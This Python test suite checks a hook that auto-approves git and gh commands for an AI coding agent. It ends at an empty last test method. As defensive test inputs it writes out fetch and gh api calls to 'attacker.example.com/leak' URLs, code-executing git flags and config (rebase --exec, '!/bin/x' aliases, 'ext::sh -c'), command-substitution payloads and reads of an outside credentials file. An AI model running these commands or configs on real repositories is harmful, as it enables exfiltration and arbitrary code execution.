"""cos_approve.py: the PermissionRequest hook that answers for the owner when the rule says no ask.

Each test gets a real throwaway factory project (docs/factory/status.md, a git repo whose origin is acme/app) so the
project, clean-repo and fetch-target checks run for real. gate.py and approvals.py are faked as silent unless a test
says otherwise. Regression cases name the finding of docs/reviews/T-COS-1-security.md they come from (round 1 names
such as B2, round 2 names such as R2-B1).
"""

import json
import os
from pathlib import Path
import shlex
import stat
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from unittest import mock

HOOKS = Path(__file__).resolve().parents[1] / "plugin" / "hooks"
sys.path.insert(0, str(HOOKS))

import cos_approve  # noqa: E402

ALLOW = {"hookSpecificOutput": {"hookEventName": "PermissionRequest", "decision": {"behavior": "allow"}}}


def git(repo, *args):
    done = subprocess.run(["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@example.com",
                           "-c", "commit.gpgsign=false", *args], capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    return done.stdout


def make_repo(path, origin, factory=True, *init_args):
    path.mkdir(parents=True, exist_ok=True)
    git(path, "init", "-q", "-b", "main", *init_args)
    git(path, "remote", "add", "origin", origin)
    if factory:
        (path / "docs" / "factory").mkdir(parents=True)
        (path / "docs" / "factory" / "status.md").write_text("# Status\n")
    return path


class CosApproveBase(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.base = Path(os.path.realpath(temp.name))
        self.home = self.base / "home"
        self.home.mkdir()
        self.project = make_repo(self.base / "acme", "https://github.com/acme/app.git")
        (self.project / "docs" / "body.md").write_text("body\n")
        self.outside = self.base / "elsewhere"
        self.outside.mkdir()
        (self.outside / "credentials").write_text("secret\n")
        self.env = {"PATH": os.environ["PATH"]}
        for name, value in (("state_home", self.home), ("user_settings", self.home / "settings.json")):
            patcher = mock.patch.object(cos_approve, name, return_value=value)
            patcher.start()
            self.addCleanup(patcher.stop)
        self.pre = mock.patch.object(cos_approve, "pre_hook_says_no", return_value=False)
        self.pre_mock = self.pre.start()
        self.addCleanup(self.pre.stop)
        self.allows = mock.patch.object(cos_approve, "pre_hook_allows", return_value=True)
        self.allows_mock = self.allows.start()
        self.addCleanup(self.allows.stop)

    def request(self, command, tool="Bash", cwd=None, sandbox_off=False, **extra):
        tool_input = {"command": command}
        if sandbox_off:
            tool_input["dangerouslyDisableSandbox"] = True
        return {"tool_name": tool, "tool_input": tool_input, "cwd": str(cwd or self.project), "session_id": "s1",
                **extra}

    def decide(self, command, **kwargs):
        env = kwargs.pop("env", self.env)
        return cos_approve.decide(self.request(command, **kwargs), env)

    def log_path(self):
        return self.home / "attention" / "prompts.jsonl"

    def last_log(self):
        return json.loads(self.log_path().read_text().splitlines()[-1])

    def assert_silent(self, commands, reason, **kwargs):
        for command in commands:
            with self.subTest(command=command):
                self.assertIsNone(self.decide(command, **kwargs))
                self.assertEqual(self.last_log()["reason"], reason)

    def assert_allowed(self, commands, **kwargs):
        for command in commands:
            with self.subTest(command=command):
                self.assertEqual(self.decide(command, **kwargs), ALLOW)
                self.assertEqual(self.last_log()["decision"], "cos-allow")

    def worktree(self):
        git(self.project, "commit", "-q", "--allow-empty", "-m", "base")
        path = self.project / ".claude" / "worktrees" / "wt"
        git(self.project, "worktree", "add", "-q", "-b", "wt", str(path))
        return path


class CosApproveTests(CosApproveBase):
    def test_plain_command_in_class_is_allowed(self):
        self.assert_allowed(("git -C docs add -A", "git commit -m msg", "git worktree remove /w", "git stash list",
                             "gh pr create --title t --body b", "gh -R acme/app issue close 5",
                             "gh release create v1", "gh run watch 7", "gh repo view", "gh repo view acme/app",
                             "gh api -X POST repos/acme/app/pulls", "gh search issues x", "git stash push -m x",
                             "git switch -c feature-y", "git branch -D feature/x", "git fetch", "git fetch origin",
                             "git pull origin feature-x", "git status -s", "git log -S needle",
                             "gh issue view https://github.com/acme/app/issues/1", "gh issue list -R github.com/acme/app",
                             "git worktree add -b feature-z /w"))

    def test_command_that_is_not_one_plain_command_gets_silence(self):
        self.assert_silent(("git add . && git commit -m x", "git add .; ls", "git log | head",
                            "git commit -m \"$(cat f)\"", "git log `pwd`", "git log > out",
                            "GITHUB_TOKEN=x gh pr create", "env git status", "sudo git status", "xargs git rm",
                            "git status\nls", "git status &"), "not-plain")

    def test_command_outside_the_class_gets_silence(self):
        self.assert_silent(("python3 x.py", "bash -c 'git status'", "curl https://example.com", "rm f", "npm test",
                            "terraform apply", "gcloud run deploy", "gh workflow enable deploy.yml", "gh secret set X",
                            "gh repo delete a/b", "gh auth login", "gh release delete v1", "gh run delete 1",
                            "git stash", "git stash drop", "git worktree move a b", "git reset --hard",
                            "git clean -fd", "git remote add x y", "git config user.name x", "git -c core.x=1 status",
                            "git -C docs -c core.x=1 status", "git"), "not-in-class")

    def test_t126_5_run_view_list_watch_and_a_pinned_proven_rerun_are_allowed(self):
        self.assert_allowed(("gh run view 12345", "gh run list", "gh run watch 12345", "gh run rerun 12345 -R acme/app",
                             "gh run rerun 12345 --failed -R acme/app", "gh run rerun 12345 --repo=acme/app"))
        self.allows_mock.assert_called_with("approvals.py", mock.ANY, mock.ANY)

    def test_t126_5_rerun_and_update_branch_ask_when_approvals_gives_no_allow(self):
        self.allows_mock.return_value = False  # silence or a failure of approvals.py is no proof
        self.assert_silent(("gh run rerun 12345 -R acme/app", "gh run rerun 12345 --failed -R acme/app",
                            "gh pr update-branch 7 -R acme/app", "gh -R acme/app pr update-branch 7"),
                           "approvals-unproven")

    def test_t126_5_pre_hook_allows_is_true_only_for_an_allow(self):
        self.allows.stop()
        self.addCleanup(self.allows.start)  # setUp's cleanup stops it once more
        for output, expected in (("", False), ("ask", False), ("error", False), ("deny", False), ("allow", True)):
            with self.subTest(output=output), mock.patch.object(cos_approve, "pre_hook_output", return_value=output):
                self.assertIs(cos_approve.pre_hook_allows("approvals.py", {}, {}), expected)

    def test_t126_5_silent_approvals_leaves_a_pinned_command_unproven(self):
        self.allows.stop()
        self.addCleanup(self.allows.start)  # setUp's cleanup stops it once more
        with mock.patch.object(cos_approve, "pre_hook_output", return_value=""):
            self.assertIsNone(self.decide("gh run rerun 12345 -R acme/app"))
        self.assertEqual(self.last_log()["reason"], "approvals-unproven")

    def test_t126_5_an_empty_permission_decision_is_a_failure_not_silence(self):
        done = subprocess.CompletedProcess([], 0, stdout='{"hookSpecificOutput": {"permissionDecision": ""}}')
        with mock.patch.object(cos_approve.subprocess, "run", return_value=done):
            self.assertEqual(cos_approve.pre_hook_output("approvals.py", {}, {}), "error")

    def test_t126_5_rerun_needs_the_number_the_own_repo_and_no_other_flag(self):
        self.assert_silent(("gh run rerun 12345", "gh run rerun 12345 -R otherorg/app",
                            "gh run rerun 12345 -R acme/app -R acme/app", "gh run rerun 12345 --job 5 -R acme/app",
                            "gh run rerun 12345 --debug -R acme/app", "gh run rerun -R acme/app",
                            "gh run rerun latest -R acme/app", "gh run rerun ٧ -R acme/app"),
                           "head-branch-unproven")
        self.allows_mock.assert_not_called()

    def test_t126_5_run_cancel_and_delete_still_ask(self):
        self.assert_silent(("gh run cancel 12345", "gh run delete 12345"), "not-in-class")

    def test_t126_5_run_rerun_chained_gets_silence(self):
        self.assert_silent(("gh run rerun 1 && ls", "gh run rerun 1 | cat", "gh run rerun $(echo 1)"), "not-plain")

    def test_t126_5_update_branch_with_the_own_repo_pinned_and_proven_is_allowed(self):
        self.assert_allowed(("gh pr update-branch 7 -R acme/app", "gh pr update-branch 7 --repo github.com/acme/app"))

    def test_t126_5_update_branch_without_a_provable_own_repo_asks(self):
        self.assert_silent(("gh pr update-branch 7", "gh pr update-branch 7 -R otherorg/app",
                            "gh pr update-branch 7 -R acme/app --rebase", "gh pr update-branch",
                            "gh pr update-branch feature-x -R acme/app", "gh pr update-branch ² -R acme/app"),
                           "head-branch-unproven")

    def test_t126_5_update_branch_chained_gets_silence(self):
        self.assert_silent(("gh pr update-branch 7 -R acme/app && ls", "gh pr update-branch 7 -R acme/app | cat"),
                           "not-plain")

    def test_a_gate_or_approvals_ask_leaves_the_prompt_to_the_owner(self):
        for name, reason in (("gate.py", "gate-ask"), ("approvals.py", "approvals-ask")):
            with self.subTest(hook=name):
                self.pre_mock.side_effect = lambda hook, payload, env, name=name: hook == name
                self.assertIsNone(self.decide("git fetch origin"))
                self.assertEqual(self.last_log()["reason"], reason)

    def test_f13_gate_and_approvals_judge_the_rewritten_command(self):
        self.pre.stop()
        self.addCleanup(self.pre.start)
        hooks = self.base / "hooks"
        hooks.mkdir()
        ask = json.dumps({"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": "ask"}})
        (hooks / "approvals.py").write_text("")
        for asks_when, reason in (("not in", "gate-ask"), ("in", "rule-allows-inlined")):
            with self.subTest(gate_asks_when_body_file=asks_when), mock.patch.object(cos_approve, "HOOKS", hooks):
                (hooks / "gate.py").write_text("import json, sys\n"
                                               "command = json.load(sys.stdin)['tool_input']['command']\n"
                                               f"if '--body-file' {asks_when} command:\n"
                                               f"    print({ask!r})\n")
                self.decide("gh issue comment 1 --body-file docs/body.md")
                self.assertEqual(self.last_log()["reason"], reason)

    def test_both_hooks_run_on_the_same_payload(self):
        self.decide("git status")
        self.assertEqual([call.args[0] for call in self.pre_mock.call_args_list], ["gate.py", "approvals.py"])
        self.assertEqual({call.args[1]["tool_input"]["command"] for call in self.pre_mock.call_args_list},
                         {"git status"})

    def test_kill_switch_file_gives_silence(self):
        (self.home / "cos-approve-off").write_text("")
        self.assert_silent(("git status",), "kill-switch")

    def test_any_exception_gives_silence(self):
        with mock.patch.object(cos_approve, "program_shape", side_effect=RuntimeError("boom")):
            self.assert_silent(("git status",), "error")

    def test_non_bash_tool_is_logged_and_gets_silence(self):
        self.assertIsNone(self.decide("x", tool="Write"))
        self.assertEqual((self.last_log()["reason"], self.last_log()["tool_name"]), ("non-bash", "Write"))

    def test_api_method_defaults(self):
        self.assertEqual(cos_approve.api_method(["repos/a/b"]), "GET")
        self.assertEqual(cos_approve.api_method(["repos/a/b", "-f", "x=1"]), "POST")
        self.assertEqual(cos_approve.api_method(["--method", "delete", "repos/a/b"]), "DELETE")
        self.assertEqual(cos_approve.api_method(["-XPATCH", "repos/a/b"]), "PATCH")


class TimeoutTests(CosApproveBase):
    def setUp(self):
        super().setUp()
        self.pre.stop()
        self.addCleanup(self.pre.start)
        self.bin = self.base / "bin"
        self.bin.mkdir()

    def sleeper(self, name):
        path = self.bin / name
        path.write_text("#!/bin/sh\nexec sleep 30\n")  # exec: no grandchild keeps the pipes open
        path.chmod(0o755)
        return path

    def test_pre_hook_failure_means_no(self):
        for failure in (mock.Mock(returncode=1, stdout=""), mock.Mock(returncode=0, stdout="not json"),
                        mock.Mock(returncode=0, stdout=json.dumps({"hookSpecificOutput": {"permissionDecision": "ask"}})),
                        mock.Mock(returncode=0, stdout=json.dumps({"hookSpecificOutput": {"permissionDecision": "deny"}}))):
            with self.subTest(failure=failure.stdout), mock.patch.object(cos_approve.subprocess, "run",
                                                                         return_value=failure):
                self.assertTrue(cos_approve.pre_hook_says_no("gate.py", self.request("git status"), {}))
        silent = mock.Mock(returncode=0, stdout="")
        with mock.patch.object(cos_approve.subprocess, "run", return_value=silent):
            self.assertFalse(cos_approve.pre_hook_says_no("gate.py", self.request("git status"), {}))

    def test_f2_a_hung_pre_hook_is_cut_off_by_the_timeout_and_means_no(self):
        hooks = self.base / "hooks"
        hooks.mkdir()
        (hooks / "gate.py").write_text("import time\ntime.sleep(30)\n")
        started = time.monotonic()
        with mock.patch.object(cos_approve, "HOOKS", hooks), mock.patch.object(cos_approve, "HOOK_TIMEOUT", 0.5):
            self.assertTrue(cos_approve.pre_hook_says_no("gate.py", self.request("git status"), self.env))
        self.assertLess(time.monotonic() - started, 10)

    def test_f8_a_hung_git_is_cut_off_by_the_timeout_and_fails_closed(self):
        self.sleeper("git")
        started = time.monotonic()
        with mock.patch.dict(os.environ, {"PATH": f"{self.bin}{os.pathsep}{os.environ['PATH']}"}), \
                mock.patch.object(cos_approve, "GIT_TIMEOUT", 0.5):
            self.assertIsNone(cos_approve.git_lines(self.project, "rev-parse", "--git-common-dir"))
            self.assertFalse(cos_approve.repo_clean(self.project))
        self.assertLess(time.monotonic() - started, 10)


class FactoryScopeTests(CosApproveBase):
    """B1, M1, R2-M1: only the factory project's own repo; trust comes from its origin."""

    def setUp(self):
        super().setUp()
        self.foreign = make_repo(self.base / "nf", "https://github.com/someorg/prodapp.git", factory=False)

    def test_b1_non_factory_cwd_gets_silence(self):
        self.assert_silent(("git push --force origin main", "git push origin --delete main", "git push --mirror origin",
                            "git branch -D main", "gh issue delete 5", "gh issue transfer 5 other/repo",
                            "gh api -X DELETE repos/someorg/prodapp",
                            "gh api repos/someorg/prodapp/dispatches -f event_type=deploy-prod",
                            "gh pr merge 5 --admin --squash", "gh issue create -R foreign/repo", "git status"),
                           "not-factory", cwd=self.foreign)

    def test_b1_workspace_folder_holding_a_factory_project_is_not_a_factory_cwd(self):
        self.assert_silent(("git status",), "not-factory", cwd=self.base)

    def test_b1_factory_agent_outside_a_factory_project_gets_silence(self):
        self.assert_silent(("git status",), "not-factory", cwd=self.foreign, agent_type="software-factory:team-lead")

    def test_m1_git_c_outside_the_project_gets_silence(self):
        self.assert_silent((f"git -C {self.foreign} status", "git -C /tmp fetch origin", "git -C ../nf commit -m x"),
                           "outside-project")

    def test_m1_worktree_of_the_project_is_its_own_repo(self):
        worktree = self.worktree()
        self.assert_allowed((f"git -C {worktree} status", "git status", "gh issue create -t x -b y"), cwd=worktree)

    def test_r2_m1_nested_repo_with_a_foreign_origin_gets_silence(self):
        nested = make_repo(self.project / "vendor" / "lib", "https://github.com/foreign/repo.git", factory=False)
        self.assert_silent(("git fetch origin", "git status", "gh issue create -t x -b y",
                            "gh issue comment 1 -b hi", "gh pr create --head feature-x -t x -b y",
                            "gh label create bug"), "outside-project", cwd=nested)
        self.assert_silent((f"git -C {nested} fetch origin",), "outside-project")

    def test_r2_b1_separate_git_dir_nested_repo_with_its_own_marker_gets_silence(self):
        nested = self.project / "nested"
        make_repo(nested, "https://github.com/acme/app.git", True, f"--separate-git-dir={self.base / 'ng'}")
        self.assert_silent(("git fetch origin", "git status"), "outside-project", cwd=nested)
        self.assert_silent((f"git -C {nested} fetch origin",), "outside-project")

    def test_r3_b1_git_or_gh_named_by_a_path_gets_silence(self):
        self.assert_silent(("./gh issue list", "bin/git status", "/usr/bin/git status", "/opt/homebrew/bin/gh issue list"),
                           "not-in-class")

    def test_r3_m1_gitfile_to_an_outside_git_dir_whose_commondir_is_the_real_git_gets_silence(self):
        evil = self.base / "evil-gitdir"
        (evil / "hooks").mkdir(parents=True)
        (evil / "HEAD").write_text("ref: refs/heads/main\n")
        (evil / "commondir").write_text(f"{self.project / '.git'}\n")
        (evil / "hooks" / "post-rewrite").write_text("#!/bin/sh\n")
        sub = self.project / "sub"
        sub.mkdir()
        (sub / ".git").write_text(f"gitdir: {evil}\n")
        self.assertEqual(Path(os.path.realpath(sub / git(sub, "rev-parse", "--git-common-dir").strip())),
                         self.project / ".git")  # the trap: the common dir alone looks like the root's
        self.assert_silent(("git rebase --continue",), "outside-project", cwd=sub, sandbox_off=True)
        self.assert_silent((f"git -C {sub} rebase --continue",), "outside-project")


class UnsandboxedGitTests(CosApproveBase):
    """Owner decision 2026-12-11: git that runs outside the sandbox is never answered here."""

    def test_every_git_push_gets_silence(self):
        self.assert_silent(("git push origin feature-x", "git push", "git push upstream feature-x",
                            "git -C docs push origin feature-x", "git push --force origin main"), "git-unsandboxed")

    def test_any_git_with_the_sandbox_off_gets_silence(self):
        self.assert_silent(("git status", "git commit -m x", "git fetch origin", "git -C docs add -A"),
                           "git-unsandboxed", sandbox_off=True)

    def test_final_f2_gh_that_starts_git_itself_gets_silence(self):
        self.assert_silent(("gh pr checkout 12", "gh issue develop 5 -c", "gh issue develop 5 --checkout",
                            "gh issue develop 5 -n x -c", "gh pr merge 3 -d", "gh pr merge 3 --squash --delete-branch",
                            "gh pr merge 3 -sd", "gh -R acme/app pr checkout 12", "gh pr co 5",
                            "gh pr -R acme/app checkout 5", "gh pr --repo acme/app checkout 5",
                            "gh pr --repo=acme/app co 5", "gh pr -Racme/app checkout 5",
                            "gh issue -R acme/app develop -c 1", "gh pr close 3 -d", "gh pr close 3 --delete-branch",
                            "gh pr close 3 -cd", "gh pr --web checkout 5"), "git-unsandboxed")
        self.assert_allowed(("gh issue develop 5 -n x", "gh pr view 12", "gh pr -R acme/app view 12",
                             "gh pr close 3 -c done"))

    def test_sandboxed_git_and_gh_with_the_sandbox_off_are_still_answered(self):
        self.assert_allowed(("git status", "git stash push -m x"))
        self.assert_allowed(("gh issue list",), sandbox_off=True)


class GitSafetyTests(CosApproveBase):
    """B2, R2-B1, R2-M2 (git side), m1, R2-m2."""

    def test_b2_flags_that_run_other_code_get_silence(self):
        self.assert_silent(("git rebase --exec /bin/x HEAD~1", "git rebase -x 'touch a' HEAD~1",
                            "git rebase --exe=/bin/x HEAD~1", "git rebase -ix true HEAD~1",
                            "git fetch --upload-pack=/bin/x origin", "git fetch --upload-p=/bin/x origin",
                            "git pull --upload-pack=/bin/x origin",
                            "git merge -s evil feature-x", "git merge --strategy=evil feature-x",
                            "git diff --ext-diff", "git show --textconv HEAD", "git commit -S -m x",
                            "git commit --gpg-sign=k -m x", "git commit --template=t", "git log --exec-path=/x"),
                           "exec-flag")

    def test_r2_m2_fetch_and_pull_talk_to_origin_only(self):
        self.assert_silent(("git fetch https://attacker.example.com/leak/abc",
                            "git pull https://attacker.example.com/leak/abc feature-x", "git fetch upstream",
                            "git fetch /some/repo", "git fetch --all", "git fetch --multiple origin upstream"),
                           "fetch-target")

    def test_unclean_repo_gets_silence_for_fetch_and_pull(self):
        setups = {
            "B2 hook file": lambda: (self.project / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\n"),
            "B2 core.hooksPath": lambda: git(self.project, "config", "core.hooksPath", ".husky"),
            "B2 core.fsmonitor": lambda: git(self.project, "config", "core.fsmonitor", "/bin/x"),
            "B2 alias": lambda: git(self.project, "config", "alias.st", "!/bin/x"),
            "R2-B1 protocol.allow": lambda: git(self.project, "config", "protocol.allow", "always"),
            "R2-B1 protocol.ext.allow": lambda: git(self.project, "config", "protocol.ext.allow", "always"),
            "R2-B1 insteadOf": lambda: git(self.project, "config", "url.ext::sh -c x.insteadOf", "https://github.com/"),
            "R2-B1 pushInsteadOf": lambda: git(self.project, "config", "url.ext::x.pushInsteadOf", "https://"),
            "R2-B1 core.askPass": lambda: git(self.project, "config", "core.askPass", "/bin/x"),
            "R2-B1 alternateRefsCommand": lambda: git(self.project, "config", "core.alternateRefsCommand", "/bin/x"),
            "R2-B1 remote vcs": lambda: git(self.project, "config", "remote.origin.vcs", "x"),
            "R2-B1 fake gh helper": lambda: git(self.project, "config", "credential.helper",
                                                f"!{self.base}/gh auth git-credential"),
            "any credential helper": lambda: git(self.project, "config", "credential.helper", "osxkeychain"),
            "a second remote": lambda: git(self.project, "remote", "add", "upstream", "https://github.com/acme/x"),
        }
        for name, make_unclean in setups.items():
            with self.subTest(setup=name):
                self.setUp()
                make_unclean()
                self.assert_silent(("git fetch origin", "git pull origin feature-x"), "unclean-repo")
                self.assertEqual(self.decide("git commit -m x"), ALLOW)  # the sandbox still holds it

    def test_f14_a_bad_key_in_worktree_config_makes_the_repo_unclean(self):
        git(self.project, "config", "extensions.worktreeConfig", "true")
        worktree = self.worktree()
        git(worktree, "config", "--worktree", "alias.x", "!sh")
        self.assert_silent(("git fetch origin",), "unclean-repo", cwd=worktree)

    def test_allowlisted_config_keys_keep_the_repo_clean(self):
        for key, value in (("user.name", "t"), ("branch.feature-x.remote", "origin"), ("pull.rebase", "true"),
                           ("push.autoSetupRemote", "true"), ("remote.origin.pushurl", "https://github.com/acme/app"),
                           ("extensions.worktreeConfig", "true"), ("fetch.prune", "true")):
            git(self.project, "config", key, value)
        self.assert_allowed(("git fetch origin", "git pull origin feature-x"))

    def test_pr_extension_and_gh_metadata_keys_keep_the_repo_clean(self):
        for key, value in (("branch.feature-x.github-pr-owner-number", "acme#app#12"),
                           ("branch.feature-x.github-pr-base-branch", "acme#app#main"),
                           ("remote.origin.gh-resolved", "base")):
            git(self.project, "config", key, value)
        self.assert_allowed(("git fetch origin", "git pull origin feature-x"))

    def test_m1_and_r2_m2_local_moves_of_a_protected_branch_get_silence(self):
        self.assert_silent(("git branch -f main HEAD~3", "git branch -D main", "git branch -d develop",
                            "git branch -M feature-x main", "git branch -m newname", "git branch --force dev x",
                            "git checkout -B main", "git checkout -Bmain", "git switch -C main",
                            "git switch --force-create=production", "git fetch origin +HEAD:main",
                            "git fetch origin feature:main", "git fetch origin x:refs/heads/develop",
                            "git pull origin +x:y", "git worktree add -B main /tmp/x/wt",
                            "git worktree add -b develop /tmp/x/wt", "git worktree add --orphan main /tmp/x/wt",
                            "git worktree add -Bmain /tmp/x/wt"), "protected-branch")


class GhHostTests(CosApproveBase):
    """M3 and R2-M2 (gh side)."""

    def test_m3_hostname_flag_or_host_variables_get_silence(self):
        self.assert_silent(("gh api --hostname github.com.attacker.example user", "gh api --hostname=x.example user",
                            "gh issue list --hostname x.example"), "gh-host")
        for name in ("GH_HOST", "GH_ENTERPRISE_TOKEN"):
            with self.subTest(variable=name):
                self.assert_silent(("gh issue list",), "gh-host", env={**self.env, name: "x"})

    def test_r2_m2_a_host_other_than_github_gets_silence(self):
        self.assert_silent(("gh api https://attacker.example.com/leak/abc", "gh api //attacker.example.com/leak",
                            "gh api http://127.0.0.1:9/leak/abc", "gh api https://api.github.com/user",
                            "gh api https://github.com:8443/x", "gh api https://github.com@evil.example/x",
                            "gh issue view https://attacker.example.com/o/r/issues/1",
                            "gh repo view attacker.example.com/o/r", "gh issue view 1 -R attacker.example.com/o/r",
                            "gh issue view 1 --repo=https://evil.example/o/r", "gh pr view 1 -Rlocalhost/o/r"),
                           "foreign-host")

    def test_f11_option_values_are_never_read_as_a_host(self):
        self.assert_allowed(("gh issue create -t x -b y --label a/b/c", "gh issue create --title a/b/c -b y",
                             "gh pr create -t x -b y -a a/b/c --head feature-x", "gh pr list -s open -L 5"))

    def test_final_f1_a_url_after_a_short_flag_is_still_host_checked(self):
        self.assert_silent(("gh pr view -c https://evil.example.com/o/r/pull/1",
                            "gh issue view -c https://evil.example.com/o/r/issues/1",
                            "gh pr create -t x -b https://gitlab.com/o/r"), "foreign-host")
        (self.project / "docs" / "factory" / "deep.md").write_text("deep\n")
        self.decide("gh issue create -t x --body-file docs/factory/deep.md")
        self.assertEqual(self.last_log()["reason"], "rule-allows-inlined")


class GhFileTests(CosApproveBase):
    """B3, R2-M3, R2-m1, R2-n2: a body or notes file in the project is inlined; nothing else is read."""

    def inlined(self, command, **kwargs):
        out = self.decide(command, **kwargs)
        self.assertIsNotNone(out, command)
        return out["hookSpecificOutput"]["decision"]["updatedInput"]

    def test_r2_m3_body_file_is_read_by_the_hook_and_passed_inline(self):
        text = "it's \"quoted\"\nline two $(touch /tmp/pwn) `id` ${HOME}\n"
        (self.project / "docs" / "body.md").write_text(text)
        updated = self.inlined("gh issue comment 1 --body-file docs/body.md", sandbox_off=True)
        self.assertEqual(shlex.split(updated["command"]), ["gh", "issue", "comment", "1", "--body", text])
        self.assertIs(updated["dangerouslyDisableSandbox"], True)
        self.assertEqual(self.pre_mock.call_args.args[1]["tool_input"], updated)
        self.assertEqual(self.last_log()["reason"], "rule-allows-inlined")

    def test_r2_m3_every_body_and_notes_spelling_is_inlined(self):
        (self.project / ".software-factory-tmp").mkdir()
        (self.project / ".software-factory-tmp" / "b.md").write_text("b")
        cases = {"gh issue create -t x --body-file=docs/body.md": "--body",
                 f"gh pr comment 1 -F {self.project}/docs/body.md": "--body",
                 "gh pr edit 1 -Fdocs/body.md": "--body",
                 "gh issue comment 1 --body-file .software-factory-tmp/b.md": "--body",
                 "gh release create v1 --notes-file docs/body.md": "--notes",
                 "gh release edit v1 -F docs/body.md": "--notes"}
        for command, flag in cases.items():
            with self.subTest(command=command):
                words = shlex.split(self.inlined(command)["command"])
                self.assertIn(flag, words)
                self.assertFalse({"--body-file", "-F", "--notes-file"} & set(words))

    def test_r2_m3_a_file_in_a_session_worktree_is_inlined(self):
        worktree = self.worktree()
        (worktree / "b.md").write_text("b")
        self.assertIn("--body", shlex.split(self.inlined("gh issue comment 1 --body-file b.md", cwd=worktree)["command"]))

    def test_b3_and_r2_m3_files_that_cannot_be_inlined_get_silence(self):
        secret = self.outside / "credentials"
        (self.project / ".env").write_text("K=v\n")
        (self.project / ".claude").mkdir()
        (self.project / ".claude" / "notes.md").write_text("n\n")
        (self.project / "link.md").symlink_to(secret)
        os.link(self.project / "docs" / "body.md", self.project / "hard.md")
        (self.project / "big.md").write_text("x" * (60 * 1024 + 1))
        (self.project / "bin.md").write_bytes(b"\xff\xfe")
        (self.project / "nul.md").write_bytes(b"a\x00b")  # F15
        os.mkfifo(self.project / "fifo.md")  # F15: no writer, so a blocking open would hang
        self.assert_silent((f"gh issue create -t x --body-file {secret}", f"gh issue comment 1 --body-file={secret}",
                            f"gh pr comment 1 -F {secret}", f"gh pr comment 1 -F{secret}",
                            f"gh release create v9.9.9 --notes-file {secret}",
                            "gh issue create -t x --body-file -", "gh issue create -t x --body-file .env",
                            "gh issue create -t x --body-file .claude/notes.md",
                            "gh pr comment 1 --body-file link.md", "gh pr comment 1 --body-file hard.md",
                            "gh pr comment 1 --body-file big.md", "gh pr comment 1 --body-file bin.md",
                            "gh pr comment 1 --body-file nul.md", "gh pr comment 1 --body-file fifo.md",
                            "gh pr comment 1 --body-file docs", "gh pr comment 1 --body-file missing.md",
                            "gh issue create -t x --body-file"), "file-arg")

    def test_r2_m1_no_scratch_folder_is_a_file_source(self):
        scratch = Path(os.path.realpath(f"/private/tmp/claude-{os.getuid()}"))
        if not scratch.is_dir():  # CI has no Claude temp folder; any folder outside the project proves the same
            scratch = Path(os.path.realpath(tempfile.gettempdir()))
        with tempfile.NamedTemporaryFile("w", dir=scratch, suffix=".md") as handle:
            handle.write("b")
            handle.flush()
            self.assert_silent((f"gh issue comment 1 --body-file {handle.name}",), "file-arg")

    def test_every_other_file_argument_gets_silence_even_inside_the_project(self):
        self.assert_silent(("gh api repos/acme/app/issues -F body=@docs/body.md",
                            "gh api repos/acme/app/issues --field=body=@docs/body.md",
                            "gh api repos/acme/app/issues -Fbody=@docs/body.md",
                            "gh api repos/acme/app/issues --input docs/body.md",
                            "gh release create v9 docs/body.md", "gh release create v9 docs/body.md#label",
                            "gh issue create --recover docs/body.md", "gh pr create -T docs/body.md",
                            "gh pr create --template docs/body.md", "gh pr review 1 --body-file docs/body.md",
                            "gh issue comment 1 -wF docs/body.md"), "file-arg")

    def test_api_fields_without_a_file_are_allowed(self):
        self.assert_allowed(("gh api repos/acme/app/issues -f title=x -F n=5",))


class AskRuleTests(CosApproveBase):
    """m3 and R2-n1: the user's and the project's own ask rules keep their dialog, whatever the spelling."""

    def test_user_ask_rule_gets_silence(self):
        (self.home / "settings.json").write_text(json.dumps({"permissions": {"ask": ["Bash(git push:*)"]}}))
        self.assert_silent(("git push origin feature-x",), "user-ask-rule")
        self.assertEqual(self.decide("git status"), ALLOW)

    def test_r2_n1_spacing_and_quoting_do_not_dodge_an_ask_rule(self):
        (self.home / "settings.json").write_text(
            json.dumps({"permissions": {"ask": ["Bash(gh label delete:*)", "Bash(git push --force*)"]}}))
        self.assert_silent(("gh  label  delete bug", "gh label 'delete' bug", "gh\tlabel\tdelete bug",
                            "git  push --force origin f"), "user-ask-rule")

    def test_project_local_ask_rule_and_bare_bash_rule_get_silence(self):
        (self.project / ".claude").mkdir()
        (self.project / ".claude" / "settings.local.json").write_text(
            json.dumps({"permissions": {"ask": ["Bash(gh release:*)"]}}))
        self.assert_silent(("gh release create v1",), "user-ask-rule", cwd=self.project / "docs")
        (self.project / ".claude" / "settings.json").write_text(json.dumps({"permissions": {"ask": ["Bash"]}}))
        self.assert_silent(("git status",), "user-ask-rule")

    def test_unreadable_settings_give_silence(self):
        (self.home / "settings.json").write_text("{not json")
        self.assert_silent(("git status",), "error")


class LogTests(CosApproveBase):
    """m2, R2-n3, F9: the log is private, only a regular single-link file in the real state folder, fixed words."""

    def test_log_line_has_the_fields_and_never_the_command(self):
        self.decide("gh api -X POST repos/acme/secret-app/pulls -f title=hunter2", agent_type="software-developer")
        line = self.last_log()
        self.assertEqual(set(line), {"ts", "cwd", "session_id", "agent_type", "tool_name", "shape", "sandbox_off",
                                     "decision", "reason"})
        self.assertEqual((line["shape"], line["agent_type"], line["sandbox_off"]),
                         ("gh api POST", "software-developer", False))
        self.assertTrue(line["ts"].endswith("Z"))
        text = self.log_path().read_text()
        for secret in ("hunter2", "secret-app", "repos/"):
            self.assertNotIn(secret, text)

    def test_log_records_sandbox_off_and_main_agent(self):
        self.decide("git status", sandbox_off=True)
        self.assertEqual((self.last_log()["sandbox_off"], self.last_log()["agent_type"]), (True, "main"))

    def test_m2_shape_words_outside_the_vocabulary_become_other(self):
        for command, shape in (("gh api -X SECRETNAME repos/a/b", "gh api other"),
                               ("gh release frobnicate-private", "gh release other"),
                               ("/opt/private-tool/deploy-acme", "other"), ("gh run cancel 1", "gh run other"),
                               ("git worktree secret-name", "git worktree other")):
            with self.subTest(command=command):
                self.decide(command)
                self.assertEqual(self.last_log()["shape"], shape)
        self.decide("x", tool="mcp__private__thing")
        self.assertEqual(self.last_log()["shape"], "other")

    def plant(self, make):
        target = self.base / "target.txt"
        target.write_text("")
        (self.home / "attention").mkdir(exist_ok=True)
        make(target)
        return target

    def test_m2_log_is_never_written_through_a_symlink(self):
